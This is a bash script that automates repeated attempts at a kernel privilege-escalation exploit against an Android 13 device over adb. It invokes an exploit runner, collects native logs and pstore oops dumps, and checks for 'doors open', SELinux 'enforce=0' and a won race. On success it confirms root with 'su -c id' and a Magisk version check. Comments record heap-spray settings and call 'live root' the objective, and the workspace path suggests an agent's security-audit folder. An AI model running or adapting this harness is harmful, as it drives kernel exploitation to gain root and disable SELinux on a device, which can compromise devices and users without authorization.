#!/usr/bin/env bash
# Reproduce the documented procedure: the VERIFIED binary (gl226, sha d583e926)
# through the VERIFIED delivery path (app + shizuku), N attempts, stop at
# DOORS-OPEN.  This is not knob-tuning -- every variable that can be controlled
# has already been aligned with work/afu-1010_013546-slot1/ (the one run that
# produced a live root):
#   payload sha  d583e92647962c60...   (byte-identical, checked on device)
#   kernel       5.15.144-android13-8-gc8ae98590581-ab151 / build 379
#   spray        geometry / early-collision 16/7 @31% / queued_frag_pages=1248 /
#                flush_poked(pre=0 post=0) / mov_pages=0   -- all identical
#   config       FLUSH=0, shape A, tri=0, off=96, restamp=50000, attempts=3,
#                WTASK=pool, PAGE_LOCK off, MOVRECLAIM off, STAMP_EXACT off,
#                handshake off (62374ed timing)
# What remains is the run's own memory state, which is not a knob.
export MSYS_NO_PATHCONV=1
W="E:/Users/Documents/Agent Workspace/security-audit/work"
N="${1:-10}"
OUT="$W/hunt-gl226-$(date '+%m%d_%H%M%S')"
mkdir -p "$OUT"
echo "start $(date '+%H:%M:%S')  N=$N  out=$OUT" | tee "$OUT/summary.txt"

for i in $(seq 1 "$N"); do
  echo "=== attempt $i/$N  $(date '+%H:%M:%S') ===" | tee -a "$OUT/summary.txt"
  POSTBOOT_WAIT=0 timeout 560 bash "$W/hot.sh" "" "h$i" > "$OUT/attempt-$i.hot" 2>&1
  adb shell "cat /data/local/tmp/.ghostlock_native.log" > "$OUT/attempt-$i.native" 2>/dev/null
  adb shell "cat /sys/fs/pstore/dmesg-ramoops-0" > "$OUT/attempt-$i.oops" 2>/dev/null

  doors=$(grep -ac "doors open" "$OUT/attempt-$i.native")
  enf0=$(grep -ac "enforce=0" "$OUT/attempt-$i.native")
  won=$(grep -ac "mcast route won" "$OUT/attempt-$i.native")
  pc=$(grep -a "pc : " "$OUT/attempt-$i.oops" | tail -1 | sed 's/.*pc : //')
  gap=$(grep -a "Unlock time" "$OUT/attempt-$i.hot" | head -1 | sed 's/.*Unlock time: //')
  memf=$(adb shell "grep MemFree /proc/meminfo" 2>/dev/null | tr -d '\r' | awk '{print $2}')
  procs=$(adb shell "ls /proc | grep -c '^[0-9]'" 2>/dev/null | tr -d '\r')
  echo "  doors=$doors enforce0=$enf0 won=$won gap=$gap memfree=${memf}kB procs=$procs" | tee -a "$OUT/summary.txt"
  echo "  pc=$pc" | tee -a "$OUT/summary.txt"

  # the actual objective: live root + session Magisk
  if [ "$doors" != "0" ]; then
    echo "  *** DOORS OPEN on attempt $i ***" | tee -a "$OUT/summary.txt"
    adb shell "su -c id 2>&1; echo rc=\$?; /debug_ramdisk/magisk -v 2>&1" | tee -a "$OUT/summary.txt"
    break
  fi
  # device may still be rebooting; wait for it
  for w in $(seq 1 24); do
    s=$(adb devices | awk 'NR>1 && $1=="C101X36101815" && $2=="device"' | wc -l)
    [ "$s" = "1" ] && break
    sleep 5
  done
done
echo "done $(date '+%H:%M:%S')" | tee -a "$OUT/summary.txt"
